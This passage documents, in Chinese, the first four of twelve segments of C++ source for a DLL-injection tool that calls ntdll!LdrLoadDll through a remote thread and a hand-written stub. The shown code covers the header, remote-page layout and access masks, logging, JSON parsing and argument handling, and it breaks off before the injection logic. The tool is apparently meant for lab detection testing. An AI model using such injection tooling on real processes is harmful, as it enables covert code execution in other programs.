源码按职责分为 12 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行的 `// LdrLoadDll反射调用注入.cpp 第 n/12 段` 注释）即得可由 `构建：`/`校验：` 命令处理的单文件程序 `LdrLoadDll反射调用注入.cpp`。第 1–6 段为编译前提、日志、JSON 解析与四层配置，第 7–10 段为预检/解析、参数页、调用桩与远端调用，第 11–12 段为自检、编排与 `main`。注释按 [写作规范](../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向。

### 1. 文件头、编译期默认值、远端布局常量与受控错误

本段给出 `LdrLoadDll反射调用注入.cpp` 的用途、头文件、4 个 D02 编译期默认宏、访问掩码与远端两页偏移常量、`NTSTATUS` 常量、日志阈值与 `CardError`。`static_assert` 在编译期核对路径缓冲区与调用桩不越页、`UNICODE_STRING`/`outSlot` 位于指针对齐偏移；布局常量同时被第 8–10 段与自检复用。

```cpp
// LdrLoadDll反射调用注入.cpp 第 1/12 段：文件头、编译期默认值、远端布局常量与受控错误
// LdrLoadDll 反射调用注入 —— R-C2X-160 源文件头；仅用于已授权隔离靶场与自建 x64 靶进程。
// 用途：在目标写 UNICODE_STRING 参数页与 x64 LdrLoadDll 调用桩，以远程线程直接调用
//       ntdll!LdrLoadDll 加载自备测试 DLL，观察 Sysmon 7/8/10 与 LdrLoadDll 调用栈异常。
// 输入：<CONFIG_FILE>/--config、CSKF_* 环境变量、<TARGET_PID>、<INJECT_DLL>、<LOG_LEVEL>，
//       以及 --timeout-ms/--stub-layout/--keep-remote/--strict-ldr/--selftest。
// 依赖：Windows SDK 10.0.22621、kernel32.lib、ntdll.dll（运行时解析 LdrLoadDll）、MSVC 19.3x x64。
// 输出：stderr 上 D02 JSON Lines 日志；退出码 0–4 按 D02 第 5.1 节；--selftest 向 stdout 输出摘要。
// 边界：不联网、不写持久化、不加载真实载荷、不含真实地址/凭据/密钥，不操作关键系统或第三方进程。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // IsWow64Process2 与 QueryFullProcessImageNameW 需要 Windows 10 基线
#endif
#include <windows.h>
#include <wow64apiset.h>  // IsWow64Process2：判断目标是否是 WOW64 32 位进程
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwctype>
#include <exception>
#include <string>
#include <utility>
#include <vector>

// 编译期默认值仅作隔离靶场占位符；正式运行必须由命令行、CSKF_* 或 JSON 显式提供目标与 DLL。
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234u  // D02 <TARGET_PID> 默认值，仅示意
#endif
#ifndef CSKF_INJECT_DLL_DEFAULT
#define CSKF_INJECT_DLL_DEFAULT "C:\\lab\\app\\test-dll.dll"  // 虚构示例；须替换为自备测试 DLL 绝对路径
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"  // D02 <LOG_LEVEL> 默认值
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"  // D02 <CONFIG_FILE> 默认入口
#endif

namespace {  // 匿名命名空间贯穿第 1–12 段，于第 12 段 main 之前闭合

constexpr const char* kComponent = "ldrload";  // D02 日志 component，小写短名，全卡固定
constexpr size_t kMaxConfigBytes = 1048576;    // D02 <CONFIG_FILE> 上限 1 MiB
constexpr size_t kMaxPathChars = 260;          // D02 path 类型长度上限（UTF-16 字符数）
constexpr uint32_t kDefaultTimeoutMs = 5000;   // 等待远线程的默认超时（毫秒）
constexpr uint32_t kMinTimeoutMs = 100;
constexpr uint32_t kMaxTimeoutMs = 600000;

// 预检句柄只申请查询权限读取映像名与架构；主句柄按清单行申请四个权限，合计 0x3A。
// PROCESS_VM_READ(0x10) 用于 ReadProcessMemory 读取 outSlot 中的 HMODULE。
constexpr DWORD kAccessQuery = PROCESS_QUERY_LIMITED_INFORMATION;  // 0x1000
constexpr DWORD kAccessInject = PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION |
                                PROCESS_VM_WRITE | PROCESS_VM_READ;  // 0x2|0x8|0x20|0x10 = 0x3A

// 远端参数块固定为两页 0x2000 字节：第 0 页放 UNICODE_STRING、outSlot 与 UTF-16 路径（RW），
// 第 1 页偏移 0x1000 放 x64 调用桩（先写入，再改为 PAGE_EXECUTE_READ）。
// 同一分配内保证 lea r9,[rip+outSlot] 的 disp32 不超范围，且 UNICODE_STRING 位于 16 字节对齐基址。
constexpr DWORD kRemoteSize = 0x2000;
constexpr size_t kDataPageSize = 0x1000;
constexpr size_t kOffUnicodeString = 0x00;  // UNICODE_STRING：Length(2)+MaximumLength(2)+填充(4)+Buffer(8)
constexpr size_t kOffOutSlot = 0x10;        // PHANDLE outSlot：LdrLoadDll 写回的 HMODULE（8 字节）
constexpr size_t kOffReserved = 0x18;       // 保留 8 字节，写零
constexpr size_t kOffPathBuffer = 0x20;     // UTF-16 全路径 + NUL，最多 260 字符
constexpr size_t kOffStub = 0x1000;         // 第 1 页起始的调用桩代码
constexpr size_t kMaxPathBytes = kMaxPathChars * sizeof(wchar_t);  // 520 字节
static_assert(kOffPathBuffer + kMaxPathBytes + sizeof(wchar_t) <= kDataPageSize,
              "UTF-16 path plus NUL must fit inside data page");
static_assert(kOffStub + 128 <= kRemoteSize, "stub must fit inside code page");
static_assert(kOffUnicodeString % 8 == 0 && kOffOutSlot % 8 == 0,
              "UNICODE_STRING and outSlot must be pointer aligned");

// NTSTATUS 取值来自 ntstatus.h；这里只定义本卡用到的错误码，避免引入 WDK 头文件。
constexpr uint32_t kStatusSuccess = 0x00000000u;
constexpr uint32_t kStatusDllNotFound = 0xC0000135u;
constexpr uint32_t kStatusInvalidParameter = 0xC000000Du;
constexpr uint32_t kStatusInvalidImageFormat = 0xC000007Bu;
constexpr uint32_t kStatusDllInitFailed = 0xC0000142u;
constexpr uint32_t kStatusAccessDenied = 0xC0000022u;
constexpr uint32_t kStatusAccessViolation = 0xC0000005u;

enum LogLevelVal { kDebug = 0, kInfo = 1, kWarn = 2, kError = 3 };
int g_logLevel = kInfo;  // 配置校验完成前按 INFO 过滤，之后按 <LOG_LEVEL> 更新

// CardError：受控异常，携带 D02 退出码（0–4）、错误短码与简要原因；main 统一写 fatal 日志。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d) : code(c), shortCode(sc), detail(std::move(d)) {}
};
```

条件：见卡头前提；本段另需以 MSVC 19.3x x64、Windows SDK 10.0.22621 编译，仅对自建隔离靶进程使用；布局常量与 `static_assert` 在编译期生效，不依赖目标系统版本。
检测/噪声：无独立行为，随主流程（配置合并、远端参数页与调用桩构造、远线程执行）触发；本段只有编译期常量与静态存储，不产生内存、进程或文件事件。

### 2. 日志输出、UTF-8 与编码转换、Win32 错误映射

本段实现 `stderr` 上的 D02 JSON Lines 日志与通用辅助：`levelOf` 映射级别阈值，`jsonEscape` 转义消息，`utcNow` 生成 RFC 3339 UTC 毫秒时间戳，`emitLog` 按阈值过滤并输出固定字段与可选 `err`/`bytes`/`duration_ms`；`validUtf8` 在 JSON 解析前校验文本编码，`utf8ToWide`/`wideToUtf8`/`acpToUtf8` 统一 UTF-8 内部表示与 UTF-16 Win32 参数之间的转换，`lowerWide` 用于路径与进程名小写比较，`throwWin32` 把访问被拒与其他 Win32 错误分别归到退出码 4 与 2。

```cpp
// LdrLoadDll反射调用注入.cpp 第 2/12 段：日志输出、UTF-8 与编码转换、Win32 错误映射
// levelOf：把级别名映射为 0..3 阈值；输入配置值或日志常量，返回 -1 表示非法枚举。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return kDebug;
    if (!std::strcmp(s, "INFO")) return kInfo;
    if (!std::strcmp(s, "WARN")) return kWarn;
    if (!std::strcmp(s, "ERROR")) return kError;
    return -1;
}
// jsonEscape：按 RFC 8259 转义 msg/err 中的引号、反斜杠与 C0 控制字符；UTF-8 多字节原样保留。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        // 引号与反斜杠前补反斜杠；普通可打印字符直接追加
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        // 其余控制字符按 \u00XX 形式转义，保证单行 JSON 结构不被破坏
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：取系统时钟生成 YYYY-MM-DDTHH:MM:SS.mmmZ 的 UTC 毫秒时间戳；gmtime_s 失败概率极低不设回退。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{}; gmtime_s(&utc, &sec);
    // 固定格式拼接 UTC 时间与毫秒，日志统一带 Z 后缀
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// emitLog：向 stderr 写一行 D02 JSON Lines；低于阈值直接丢弃，写失败不影响流程与退出码。
void emitLog(int lvl, const char* levelName, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, long long bytes = -1, long long durationMs = -1) {
    // 阈值过滤：低于当前日志级别的消息丢弃，避免 DEBUG 细节淹没失败记录
    if (lvl < g_logLevel) return;
    // 固定字段：ts/level/component/event/session_id/task_id/rc/msg，session_id 与 task_id 恒空串
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"" + kComponent + "\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    // 可选字段仅按需追加，不写 null 占位；err 同样限长并转义
    if (err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    // 写 stderr 并立即刷新；管道或重定向失败不影响调用方退出码
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// winErr：把 Win32 错误码格式化为固定十进制文本，不调用 FormatMessage，避免本地化差异。
std::string winErr(DWORD e) {
    char b[64]; std::snprintf(b, sizeof(b), "Win32 error %lu", static_cast<unsigned long>(e));
    return b;
}
// hexVal：把 64 位值格式化为 0x 前缀大写十六进制，用于地址、状态码与访问掩码日志。
std::string hexVal(uint64_t v) {
    char b[32]; std::snprintf(b, sizeof(b), "0x%llX", static_cast<unsigned long long>(v));
    return b;
}
// hexBytes：把字节序列格式化为小写连续十六进制串，供 --selftest 打印调用桩字节。
std::string hexBytes(const std::vector<uint8_t>& b) {
    static const char* kHex = "0123456789abcdef";
    std::string out;
    for (uint8_t v : b) {
        // 每个字节拆成高、低 4 位两个十六进制字符
        out += kHex[(v >> 4) & 0x0F];
        out += kHex[v & 0x0F];
    }
    return out;
}
// validUtf8：按 RFC 3629 校验输入字节串；截断、非法续字节、过长编码、越界或代理区码点返回 false。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        // 按无符号字节读取，ASCII 单字节直接跳过
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        // 按首字节高位确定 2/3/4 字节序列长度，其余首字节模式非法
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                   (c & 0xF8) == 0xF0 ? 4 : 0;
        // 剩余字节不足或首字节模式非法即拒绝
        if (!n || i + n > s.size()) return false;
        // 取首字节低位有效位作为码点初值，再逐字节校验续字节并拼入低 6 位
        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        // 拒绝过长编码、超过 U+10FFFF 与 UTF-16 代理区码点
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) ||
            (n == 4 && cp < 0x10000) || cp > 0x10FFFF ||
            (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
// utf8ToWide：把内部 UTF-8 文本转 UTF-16；输入 src，成功写入 out 并返回 true，非法序列返回 false。
bool utf8ToWide(const std::string& src, std::wstring& out) {
    out.clear();
    // 空串合法；非空串先查询所需宽字符数（含结尾 NUL）
    if (src.empty()) return true;
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, src.data(),
                                static_cast<int>(src.size()), nullptr, 0);
    if (n <= 0) return false;
    // 分配后实际转换；MB_ERR_INVALID_CHARS 拒绝非法 UTF-8 序列
    out.resize(static_cast<size_t>(n));
    return MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, src.data(),
                               static_cast<int>(src.size()), &out[0], n) == n;
}
// wideToUtf8：把 UTF-16 文本转 UTF-8 供日志与 JSONL；失败返回空串，不抛异常。
std::string wideToUtf8(const std::wstring& w) {
    if (w.empty()) return {};
    // 先查询 UTF-8 字节数，再实际转换；WC_ERR_INVALID_CHARS 拒绝孤立代理项
    int n = WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.data(),
                                static_cast<int>(w.size()), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string out(static_cast<size_t>(n), '\0');
    if (WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.data(),
                            static_cast<int>(w.size()), &out[0], n, nullptr, nullptr) != n)
        return {};
    return out;
}
// acpToUtf8：把 argv/环境变量的系统代码页字节归一化为内部 UTF-8；失败返回空串。
std::string acpToUtf8(const char* s) {
    if (!s || !*s) return {};
    // 先按 CP_ACP 转为 UTF-16，再经 wideToUtf8 归一化为 UTF-8
    int n = MultiByteToWideChar(CP_ACP, 0, s, -1, nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    if (MultiByteToWideChar(CP_ACP, 0, s, -1, &w[0], n) != n) return {};
    w.resize(static_cast<size_t>(n - 1));  // 去掉转换器附加的结尾 NUL
    return wideToUtf8(w);
}
// lowerWide：按当前区域把 UTF-16 路径或进程名转小写，供大小写不敏感比较。
std::wstring lowerWide(std::wstring w) {
    for (wchar_t& c : w) c = static_cast<wchar_t>(std::towlower(c));
    return w;
}
// throwWin32：把 Win32 失败映射为受控异常；ERROR_ACCESS_DENIED 归 E_PERM(4)，其余归 E_INTERNAL(2)。
[[noreturn]] void throwWin32(DWORD e, const char* what) {
    // 仅访问被拒归入权限类退出码，其余未预期 Win32 错误归内部错误
    if (e == ERROR_ACCESS_DENIED)
        throw CardError(4, "E_PERM", std::string(what) + ": " + winErr(e));
    throw CardError(2, "E_INTERNAL", std::string(what) + ": " + winErr(e));
}
```

条件：见卡头前提；本段另需 `stderr` 可写；`utf8ToWide`/`wideToUtf8` 依赖 UTF-8/UTF-16 转换 API（Windows 10 x64 自带）；`emitLog` 写失败不改变程序退出码与流程。
检测/噪声：无独立行为，随主流程（配置合并、参数构造与远线程调用）触发；日志为本程序自产记录而非系统遥测，`msg`/`err` 不含 DLL 字节与凭据，重定向到文件时由调用方 shell 创建与写入。

### 3. 最小严格 JSON 对象解析器

本段以 `JsonDoc` 在已通过 BOM、UTF-8 与 1 MiB 限制检查的配置文本上做单遍递归下降解析：只提取顶层 `target_pid`、`inject_dll`、`log_level` 三个字段，其余字段仅校验语法并把字段名记入 `unknown`；所有层级拒绝重复键、控制字符、非法转义、孤立代理项、嵌套超过 64 层与尾部多余内容。已知字段类型不符置 `badType`（上层归 `E_VERIFY`），`target_pid` 为纯无符号整数但超过 `uint32` 置 `pidOutOfRange`（上层归 `E_ARG`）。

```cpp
// LdrLoadDll反射调用注入.cpp 第 3/12 段：最小严格 JSON 对象解析器
// JsonDoc：持有外部配置文本引用，解析期间文本必须存活；调用 parse() 后按 has*/badType 字段读取结果。
struct JsonDoc {
    const std::string& s;
    size_t p = 0; int depth = 0;
    bool badType = false, pidOutOfRange = false, hasPid = false, hasDll = false, hasLevel = false;
    uint64_t pid = 0; std::string dll, level; std::vector<std::string> unknown;
    explicit JsonDoc(const std::string& t) : s(t) {}
    // ws：跳过 RFC 8259 空白；lit：匹配 true/false/null，成功前移游标。
    void ws() { while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\r' || s[p] == '\n')) ++p; }
    bool lit(const char* v) { size_t n = std::strlen(v); if (s.compare(p, n, v) != 0) return false; p += n; return true; }
    // hex4：读取 4 位十六进制码元；剩余不足或非十六进制字符返回 false。
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            // 兼容大小写；非法字符记 -1 并返回失败
            char c = s[p++]; int d = std::isdigit(static_cast<unsigned char>(c)) ? c - '0' :
                (c >= 'a' && c <= 'f') ? c - 'a' + 10 : (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // appendUtf8：将码点按 1–4 字节 UTF-8 追加到 out（输入已排除代理项）。
    static void appendUtf8(std::string& o, unsigned int cp) {
        // 按码点范围定长度：先写续字节，再写前导字节
        unsigned int n = cp <= 0x7F ? 1 : cp <= 0x7FF ? 2 : cp <= 0xFFFF ? 3 : 4;
        for (unsigned int k = 1; k < n; ++k)
            o += static_cast<char>(0x80 | ((cp >> (6 * (n - 1 - k))) & 0x3F));
        o += static_cast<char>((n == 1 ? 0 : (0xFF << (8 - n)) & 0xFF) | (cp >> (6 * (n - 1))));
    }
    // parseString：解析引号字符串并解码转义；未闭合、控制字符、非法转义或孤立代理项返回 false。
    bool parseString(std::string& out) {
        if (p >= s.size() || s[p] != '"') return false;
        ++p; out.clear();
        while (p < s.size()) {
            // 闭合引号结束；控制字符非法；其余字节（含 UTF-8 多字节序列）原样保留
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p >= s.size()) return false;
            // 转义映射：单字符直接追加，\u 走码元与代理对逻辑
            char e = s[p++];
            switch (e) {
                case '"': out += '"'; break;      case '\\': out += '\\'; break;
                case '/': out += '/'; break;      case 'b': out += '\b'; break;
                case 'f': out += '\f'; break;     case 'n': out += '\n'; break;
                case 'r': out += '\r'; break;     case 't': out += '\t'; break;
                case 'u': {
                    // 高代理必须紧跟 \u 低代理；孤立低代理拒绝
                    unsigned int cp = 0;
                    if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {
                        if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                        p += 2; unsigned int lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000u + ((cp - 0xD800u) << 10) + (lo - 0xDC00u);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
                    appendUtf8(out, cp); break;
                }
                default: return false;
            }
        }
        return false;
    }
    // parseNumber：按 RFC 8259 解析数字，输出是否纯无符号整数、数值与 uint64 溢出标记。
    bool parseNumber(bool& pureUInt, uint64_t& value, bool& overflow) {
        pureUInt = true; value = 0; overflow = false;
        // 可选负号：出现即非纯无符号整数
        if (p < s.size() && s[p] == '-') { pureUInt = false; ++p; }
        if (p >= s.size()) return false;
        // 整数部分：单个 0 或非零开头连续数字，禁止前导零
        size_t digitsStart = p, digitsEnd = p;
        if (s[p] == '0') { ++p; digitsEnd = p; }
        else if (std::isdigit(static_cast<unsigned char>(s[p]))) {
            while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
            digitsEnd = p;
        } else return false;
        // 可选小数部分：小数点后至少一位数字
        if (p < s.size() && s[p] == '.') {
            pureUInt = false; ++p;
            if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
            while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
        }
        // 可选指数部分：e/E 后可选正负号，再至少一位数字
        if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
            pureUInt = false; ++p;
            if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
            if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
            while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
        }
        // 纯整数逐位累加并检查 uint64 溢出
        if (pureUInt) {
            for (size_t i = digitsStart; i < digitsEnd; ++i) {
                uint64_t d = static_cast<uint64_t>(s[i] - '0');
                if (value > (UINT64_MAX - d) / 10) { overflow = true; break; }
                value = value * 10 + d;
            }
        }
        return true;
    }
    // parseValue：校验任意 JSON 值；对象拒绝重复键，数组仅校验元素语法，嵌套深度上限 64。
    bool parseValue() {
        if (++depth > 64) return false;
        ws(); bool ok = false;
        if (p < s.size()) {
            char c = s[p];
            if (c == '{' || c == '[') {
                // 对象/数组共用循环：isObj 时解析键并查重，closeCh 为结束定界符
                bool isObj = c == '{'; char closeCh = isObj ? '}' : ']';
                ++p; ws(); std::vector<std::string> keys; ok = true;
                if (p < s.size() && s[p] == closeCh) ++p;
                else for (;;) {
                    if (isObj) {
                        std::string key; ws();
                        if (!parseString(key) || std::find(keys.begin(), keys.end(), key) != keys.end()) { ok = false; break; }
                        keys.push_back(key); ws();
                        if (p >= s.size() || s[p++] != ':') { ok = false; break; }
                        ws();
                    }
                    if (!parseValue()) { ok = false; break; }
                    ws(); if (p >= s.size()) { ok = false; break; }
                    // 逗号继续下一项，结束定界符闭合，其余字符非法
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == closeCh) { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '"') { std::string tmp; ok = parseString(tmp); }
            else if (c == 't') ok = lit("true");
            else if (c == 'f') ok = lit("false");
            else if (c == 'n') ok = lit("null");
            else { bool pure = false, ov = false; uint64_t v = 0; ok = parseNumber(pure, v, ov); }
        }
        --depth; return ok;
    }
    // parseRoot：解析顶层对象并提取三个已知字段；未知键只记名，已知字段类型不符置 badType 并继续校验。
    bool parseRoot() {
        if (p >= s.size() || s[p] != '{') return false;
        ++p; ws(); std::vector<std::string> keys;
        if (p < s.size() && s[p] == '}') { ++p; return true; }  // 空对象留给上层判缺字段
        for (;;) {
            std::string key; ws();
            // 键必须是字符串且顶层不允许重复键
            if (!parseString(key)) return false;
            if (std::find(keys.begin(), keys.end(), key) != keys.end()) return false;
            keys.push_back(key); ws();
            if (p >= s.size() || s[p++] != ':') return false;
            ws(); if (p >= s.size()) return false;
            if (key == "target_pid") {
                hasPid = true;
                // 数字项：负号/小数/指数不符；纯整数超 uint32 置 pidOutOfRange；其他类型置 badType 并校验语法
                if (s[p] == '-' || std::isdigit(static_cast<unsigned char>(s[p]))) {
                    bool pure = false, ov = false; uint64_t v = 0;
                    if (!parseNumber(pure, v, ov)) return false;
                    if (!pure) badType = true;
                    else if (ov || v > 0xFFFFFFFFull) pidOutOfRange = true;
                    else pid = v;
                } else { badType = true; if (!parseValue()) return false; }
            } else if (key == "inject_dll" || key == "log_level") {
                // 字符串解码存入对应字段；其他类型置 badType 并校验语法
                if (s[p] == '"') {
                    std::string value;
                    if (!parseString(value)) return false;
                    if (key == "inject_dll") { hasDll = true; dll = value; }
                    else { hasLevel = true; level = value; }
                } else { badType = true; if (!parseValue()) return false; }
            } else {
                // 未知字段只记字段名（不记值）并校验值语法
                unknown.push_back(key);
                if (!parseValue()) return false;
            }
            ws(); if (p >= s.size()) return false;
            // 逗号继续，右花括号结束，其余字符非法
            if (s[p] == ',') { ++p; continue; }
            if (s[p] == '}') { ++p; break; }
            return false;
        }
        return true;
    }
    // parse：跳过首尾空白，要求顶层对象结束后恰达文本末尾（拒绝尾随内容）。
    bool parse() {
        ws();
        if (!parseRoot()) return false;
        ws();
        return p == s.size();
    }
};
```

条件：见卡头前提；本段另需配置文本已去掉 UTF-8 BOM、通过 `validUtf8` 且不超过 1 MiB；`JsonDoc` 持有文本引用，调用期间文本必须保持有效。
检测/噪声：无独立行为，随主流程（四层配置合并）触发；纯内存解析，不产生文件、进程或内存保护事件。

### 4. 命令行选项与数值解析

本段定义 `Options` 保存命令行专有参数与显式来源标记，提供严格十进制 `parseU32`、用法文本 `usage` 与 `parseArgs`。命令行值在边界处用 `acpToUtf8` 归一化为 UTF-8，与 JSON/默认值统一；`--help` 打印用法后直接退出 0，未知参数、缺值、数值越界或枚举非法抛 `CardError(1, "E_ARG")`，不读配置、不接触任何进程。

```cpp
// LdrLoadDll反射调用注入.cpp 第 4/12 段：命令行选项与数值解析
// Options：命令行专有选项与显式来源标记；字符串字段存 UTF-8（CLI 原始字节经 acpToUtf8 归一化）。
struct Options {
    std::string configPath, logLevel, injectDll;
    bool explicitConfig = false, cliLogLevel = false, cliPid = false, cliDll = false;
    uint32_t targetPid = 0;
    uint32_t timeoutMs = kDefaultTimeoutMs;
    bool stubRowLayout = false, keepRemote = false, strictLdr = false, selftest = false;
};
// parseU32：逐字符解析无符号十进制 uint32；空串、非数字字符或超过 UINT32_MAX 返回 false，不依赖 strtoul 的 errno。
bool parseU32(const char* s, uint32_t& out) {
    if (!s || !*s) return false;
    uint64_t v = 0;
    for (const char* p = s; *p; ++p) {
        // 拒绝任何非十进制数字字符
        if (*p < '0' || *p > '9') return false;
        uint64_t d = static_cast<uint64_t>(*p - '0');
        // 乘 10 前检查溢出，防止大数回绕绕过上界校验
        if (v > (static_cast<uint64_t>(UINT32_MAX) - d) / 10) return false;
        v = v * 10 + d;
    }
    out = static_cast<uint32_t>(v);
    return true;
}
// usage：向 stdout 打印本卡命令行用法与四层配置优先级说明，无输入/返回值。
void usage() {
    std::printf("LdrLoadDll reflective-call DLL injection (R-C2X-160, lab target only)\n"
                "  --config <file>            JSON config (D02: CLI > env > JSON > macro)\n"
                "  --target-pid <pid>         target x64 lab process PID (required unless --selftest)\n"
                "  --inject-dll <path>        self-made x64 test DLL absolute path\n"
                "  --log-level <L>            DEBUG|INFO|WARN|ERROR\n"
                "  --timeout-ms <ms>          wait for remote thread, 100..600000 (default 5000)\n"
                "  --stub-layout fixed|row    fixed: real signature mapping; row: literal row stub\n"
                "  --keep-remote              keep remote pages for forensic inspection\n"
                "  --strict-ldr               abort if LdrLoadDll prologue looks hooked\n"
                "  --selftest                 offline config/layout/stub check; no process touch\n"
                "  --help                     print this message\n");
}
// parseArgs：扫描 argv 返回 Options；缺值、未知参数、数值/枚举非法抛 CardError(1,"E_ARG")。
Options parseArgs(int argc, char** argv) {
    Options o;
    for (int i = 1; i < argc; ++i) {
        std::string a(argv[i]);
        // need：取下一个 argv 作为参数值，缺值立即抛 E_ARG
        auto need = [&](const char* name) -> const char* {
            if (i + 1 >= argc) throw CardError(1, "E_ARG", std::string(name) + " requires a value");
            return argv[++i];
        };
        // argUtf8：把参数值从系统代码页归一化为 UTF-8，并拒绝空值或无法解码的字节序列
        auto argUtf8 = [&](const char* name) -> std::string {
            const char* raw = need(name);
            std::string v = acpToUtf8(raw);
            if (v.empty()) throw CardError(1, "E_ARG", std::string(name) + " must be non-empty valid text");
            return v;
        };
        // --help 不进入配置与进程逻辑，直接退出 0
        if (a == "--help") { usage(); std::exit(0); }
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--keep-remote") o.keepRemote = true;
        else if (a == "--strict-ldr") o.strictLdr = true;
        else if (a == "--config") { o.configPath = argUtf8("--config"); o.explicitConfig = true; }
        else if (a == "--log-level") { o.logLevel = argUtf8("--log-level"); o.cliLogLevel = true; }
        else if (a == "--inject-dll") { o.injectDll = argUtf8("--inject-dll"); o.cliDll = true; }
        else if (a == "--target-pid" || a == "--pid") {
            // 目标 PID 只接受十进制 uint32，0/4/当前进程等语义检查留到配置合并阶段
            if (!parseU32(need(a.c_str()), o.targetPid))
                throw CardError(1, "E_ARG", "--target-pid must be decimal uint32");
            o.cliPid = true;
        } else if (a == "--timeout-ms") {
            // 等待超时限制在 100–600000 毫秒，避免 0 或过大值挂死/过短值误超时
            uint32_t ms = 0;
            if (!parseU32(need("--timeout-ms"), ms) || ms < kMinTimeoutMs || ms > kMaxTimeoutMs)
                throw CardError(1, "E_ARG", "--timeout-ms out of range 100..600000");
            o.timeoutMs = ms;
        } else if (a == "--stub-layout") {
            // fixed 为默认真实签名映射；row 仅用于复现清单行桩的 STATUS_INVALID_PARAMETER 失败分支
            std::string v = argUtf8("--stub-layout");
            if (v == "fixed") o.stubRowLayout = false;
            else if (v == "row") o.stubRowLayout = true;
            else throw CardError(1, "E_ARG", "--stub-layout must be fixed or row");
        } else {
            // 未知参数直接拒绝，避免拼写错误被静默忽略
            throw CardError(1, "E_ARG", "unknown argument: " + a);
        }
    }
    return o;
}
```

条件：见卡头前提；`--stub-layout row` 仅用于隔离靶场对照失败分支，正式加载使用默认 `fixed`；`--timeout-ms` 与 `--target-pid` 为命令行专有参数，不扩展 D02 占位符表。
检测/噪声：参数解析阶段只读 argv 与内存，不写目标、不改保护、不建线程；`--help` 打印用法后退出 0，非法参数抛 `CardError(1,"E_ARG")` 由 `main` 记 `fatal`。

### 5. 配置路径解析、文件读取与 JSON 层

